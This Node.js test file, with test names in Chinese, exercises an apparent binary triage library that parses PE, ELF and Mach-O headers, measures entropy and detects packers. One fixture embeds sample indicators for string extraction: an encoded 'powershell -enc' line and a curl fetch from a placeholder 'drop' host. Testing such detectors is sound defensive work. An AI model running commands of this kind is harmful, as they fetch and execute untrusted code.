import test from 'node:test';
import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';

import { analyzeBinary, sniffFormat } from '../lib/binary.js';

function buildPe(options = {}) {
  const peOffset = 0x80;
  const magic = options.magic == null ? 0x20b : options.magic;
  const optionalSize = magic === 0x10b ? 0xe0 : 0xf0;
  const buffer = Buffer.alloc(0x600, 0);
  buffer.write('MZ', 0, 'latin1');
  buffer.writeUInt32LE(peOffset, 0x3c);
  buffer.writeUInt32LE(0x00004550, peOffset);
  buffer.writeUInt16LE(options.machine == null ? 0x8664 : options.machine, peOffset + 4);
  buffer.writeUInt16LE(1, peOffset + 6);
  buffer.writeUInt16LE(optionalSize, peOffset + 20);
  const optional = peOffset + 24;
  buffer.writeUInt16LE(magic, optional);
  const dirs = optional + (magic === 0x20b ? 112 : 96);
  buffer.writeUInt32LE(16, optional + (magic === 0x20b ? 108 : 92));
  if (options.signed !== false) {
    buffer.writeUInt32LE(0x400, dirs + 32);
    buffer.writeUInt32LE(16, dirs + 36);
  }
  if (options.withImports) {
    buffer.writeUInt32LE(0x1000, dirs + 8);
    buffer.writeUInt32LE(40, dirs + 12);
    buffer.writeUInt32LE(0x1040, 0x200 + 12);
    buffer.write('KERNEL32.dll', 0x240, 'latin1');
  }

  const sectionTable = optional + optionalSize;
  buffer.write('.text', sectionTable, 'latin1');
  buffer.writeUInt32LE(0x200, sectionTable + 8);
  buffer.writeUInt32LE(0x1000, sectionTable + 12);
  buffer.writeUInt32LE(0x200, sectionTable + 16);
  buffer.writeUInt32LE(0x200, sectionTable + 20);
  buffer.writeUInt32LE(0x60000020, sectionTable + 36);

  if (options.upx) buffer.write('UPX!', 0x580, 'latin1');
  if (options.mpress) buffer.write('MPRESS1', 0x580, 'latin1');
  return buffer;
}

function buildElf() {
  const buffer = Buffer.alloc(0x500, 0);
  buffer[0] = 0x7f;
  buffer[1] = 0x45;
  buffer[2] = 0x4c;
  buffer[3] = 0x46;
  buffer[4] = 2;
  buffer[5] = 1;
  buffer[6] = 1;
  buffer.writeUInt16LE(2, 16);
  buffer.writeUInt16LE(0x3e, 18);
  buffer.writeUInt32LE(1, 20);
  buffer.writeBigUInt64LE(0x100n, 40);
  buffer.writeUInt16LE(64, 52);
  buffer.writeUInt16LE(0, 54);
  buffer.writeUInt16LE(0, 56);
  buffer.writeUInt16LE(64, 58);
  buffer.writeUInt16LE(3, 60);
  buffer.writeUInt16LE(2, 62);

  const shstr = Buffer.concat([
    Buffer.from([0]),
    Buffer.from('.text'),
    Buffer.from([0]),
    Buffer.from('.shstrtab'),
    Buffer.from([0]),
  ]);
  assert.equal(shstr.length, 17);
  shstr.copy(buffer, 0x300);

  buffer.writeUInt32LE(1, 0x140);
  buffer.writeUInt32LE(1, 0x144);
  buffer.writeBigUInt64LE(0x400n, 0x140 + 24);
  buffer.writeBigUInt64LE(0x20n, 0x140 + 32);

  buffer.writeUInt32LE(7, 0x180);
  buffer.writeUInt32LE(3, 0x184);
  buffer.writeBigUInt64LE(0x300n, 0x180 + 24);
  buffer.writeBigUInt64LE(BigInt(shstr.length), 0x180 + 32);

  buffer.fill(0x41, 0x400, 0x420);
  return buffer;
}

function buildMachoBe() {
  const buffer = Buffer.alloc(32, 0);
  buffer[0] = 0xfe;
  buffer[1] = 0xed;
  buffer[2] = 0xfa;
  buffer[3] = 0xce;
  buffer.writeUInt32BE(7, 4);
  buffer.writeUInt32BE(3, 8);
  buffer.writeUInt32BE(2, 12);
  return buffer;
}

function buildMachoLe64() {
  const buffer = Buffer.alloc(32, 0);
  buffer[0] = 0xcf;
  buffer[1] = 0xfa;
  buffer[2] = 0xed;
  buffer[3] = 0xfe;
  buffer.writeUInt32LE(0x01000007, 4);
  buffer.writeUInt32LE(3, 8);
  buffer.writeUInt32LE(2, 12);
  return buffer;
}

test('sniffFormat 识别常见文件头', () => {
  assert.equal(sniffFormat(buildPe()), 'pe');
  assert.equal(sniffFormat(buildElf()), 'elf');
  assert.equal(sniffFormat(buildMachoBe()), 'macho');
  assert.equal(sniffFormat(buildMachoLe64()), 'macho');
  assert.equal(sniffFormat(Buffer.from([0x50, 0x4b, 0x03, 0x04])), 'zip');
  assert.equal(sniffFormat(Buffer.from([0x1f, 0x8b, 0x08, 0x00])), 'gzip');
  assert.equal(sniffFormat(Buffer.from('plain text here')), 'unknown');
  assert.equal(sniffFormat(Buffer.alloc(0)), 'unknown');
  assert.equal(sniffFormat(Buffer.from('MZ')), 'pe');
  // FAT Mach-O：CA FE BA BE + nfat_arch=1
  const fat = Buffer.alloc(8, 0);
  fat.writeUInt32BE(0xcafebabe, 0);
  fat.writeUInt32BE(1, 4);
  assert.equal(sniffFormat(fat), 'macho');
});

test('analyzeBinary 解析 PE64 头部和节表', () => {
  const buffer = buildPe();
  const result = analyzeBinary(buffer);
  assert.equal(result.format, 'pe');
  assert.equal(result.arch, 'x64');
  assert.equal(result.bits, 64);
  assert.equal(result.size, buffer.length);
  assert.equal(result.sha256, createHash('sha256').update(buffer).digest('hex'));
  assert.ok(result.entropy >= 0 && result.entropy < 8);
  assert.deepEqual(result.sections, [{ name: '.text', size: 0x200, entropy: 0 }]);
  assert.equal(result.signed, true);
  assert.equal(result.packer, null);
  assert.deepEqual(result.imports, []);
  assert.deepEqual(result.notes, []);
});

test('analyzeBinary 解析 PE 导入 DLL 名', () => {
  const result = analyzeBinary(buildPe({ withImports: true }));
  assert.equal(result.format, 'pe');
  assert.deepEqual(result.imports, ['KERNEL32.dll']);
  assert.ok(result.sections[0].entropy > 0);
  assert.equal(result.signed, true);
});

test('analyzeBinary 读取 PE 签名目录并支持 PE32', () => {
  const unsigned = analyzeBinary(buildPe({ signed: false }));
  assert.equal(unsigned.signed, false);
  const pe32 = analyzeBinary(buildPe({ sign: false, machine: 0x014c, magic: 0x10b }));
  assert.equal(pe32.format, 'pe');
  assert.equal(pe32.arch, 'x86');
  assert.equal(pe32.bits, 32);
});

test('analyzeBinary 对畸形 PE 不抛异常', () => {
  const broken = Buffer.concat([Buffer.from('MZ'), Buffer.alloc(100)]);
  const result = analyzeBinary(broken);
  assert.equal(result.format, 'pe');
  assert.deepEqual(result.sections, []);
  assert.equal(result.signed, null);
  assert.ok(result.notes.some((note) => note.includes('PE')));
});

test('analyzeBinary 识别 UPX / MPRESS 加壳', () => {
  const upx = analyzeBinary(buildPe({ upx: true }));
  assert.equal(upx.packer, 'upx');
  assert.ok(upx.notes.some((note) => note.includes('UPX')));
  const mpress = analyzeBinary(buildPe({ mpress: true }));
  assert.equal(mpress.packer, 'mpress');
  assert.ok(mpress.notes.some((note) => note.includes('MPRESS')));
});

test('analyzeBinary 解析 ELF64 节名和节熵', () => {
  const result = analyzeBinary(buildElf());
  assert.equal(result.format, 'elf');
  assert.equal(result.arch, 'x64');
  assert.equal(result.bits, 64);
  assert.deepEqual(result.sections.map((section) => section.name), ['.text', '.shstrtab']);
  const text = result.sections.find((section) => section.name === '.text');
  assert.equal(text.size, 0x20);
  assert.equal(text.entropy, 0);
  assert.equal(result.signed, null);
  assert.equal(result.packer, null);
  assert.deepEqual(result.notes, []);
});

test('analyzeBinary 对畸形的 ELF 不抛异常', () => {
  const result = analyzeBinary(Buffer.from([0x7f, 0x45, 0x4c, 0x46]));
  assert.equal(result.format, 'elf');
  assert.deepEqual(result.sections, []);
  assert.ok(result.notes.some((note) => note.includes('ELF')));
});

test('analyzeBinary 解析 Mach-O 32/64 位', () => {
  const be = analyzeBinary(buildMachoBe());
  assert.equal(be.format, 'macho');
  assert.equal(be.arch, 'x86');
  assert.equal(be.bits, 32);
  assert.ok(be.notes.some((note) => note.includes('filetype=2')));
  assert.equal(be.signed, null);

  const le = analyzeBinary(buildMachoLe64());
  assert.equal(le.format, 'macho');
  assert.equal(le.arch, 'x64');
  assert.equal(le.bits, 64);
});

test('analyzeBinary 从 ASCII 和 UTF-16LE 提取 URL/域名/IP/命令', () => {
  const ascii = Buffer.from(
    'https://evil.example.com/payload\n'
    + 'powershell -enc AAAA\n'
    + '185.220.101.5\n'
    + 'curl http://second.example.org/drop\n',
  );
  const wide = Buffer.from('https://wide.example.net/x', 'utf16le');
  const buffer = Buffer.concat([ascii, Buffer.alloc(4), wide, Buffer.alloc(4)]);
  const result = analyzeBinary(buffer);
  assert.equal(result.format, 'unknown');
  assert.ok(result.strings.urls.includes('https://evil.example.com/payload'));
  assert.ok(result.strings.urls.includes('http://second.example.org/drop'));
  assert.ok(result.strings.urls.includes('https://wide.example.net/x'));
  assert.ok(result.strings.domains.includes('evil.example.com'));
  assert.ok(result.strings.domains.includes('second.example.org'));
  assert.ok(result.strings.domains.includes('wide.example.net'));
  assert.deepEqual(result.strings.ips, ['185.220.101.5']);
  assert.ok(result.strings.commands.includes('powershell -enc AAAA'));
  assert.ok(result.strings.commands.includes('curl http://second.example.org/drop'));
});

test('analyzeBinary 字符串类别受 maxPerCategory 限制', () => {
  const buffer = Buffer.from(
    Array.from({ length: 10 }, (_, i) => 'https://host' + i + '.example.com/p').join('\n'),
  );
  const result = analyzeBinary(buffer, { maxPerCategory: 3 });
  assert.equal(result.strings.urls.length, 3);
  assert.equal(result.strings.domains.length, 3);
});

test('analyzeBinary 计算熵和 sha256', () => {
  const flat = analyzeBinary(Buffer.alloc(64, 0x41));
  assert.equal(flat.entropy, 0);
  const bytes = analyzeBinary(Buffer.from([0, 1, 2, 3, 4, 5, 6, 7]));
  assert.equal(bytes.entropy, 3);
  const empty = analyzeBinary(Buffer.alloc(0));
  assert.equal(empty.sha256, createHash('sha256').update(Buffer.alloc(0)).digest('hex'));
  assert.equal(empty.size, 0);
  assert.equal(empty.format, 'unknown');
  assert.ok(empty.notes.includes('空文件'));
});

test('analyzeBinary 对 ZIP/GZIP 输入不进入二进制解析', () => {
  const zip = analyzeBinary(Buffer.from([0x50, 0x4b, 0x03, 0x04, 0, 0, 0, 0]));
  assert.equal(zip.format, 'zip');
  assert.deepEqual(zip.sections, []);
  assert.equal(zip.signed, null);
  assert.deepEqual(zip.imports, []);
});
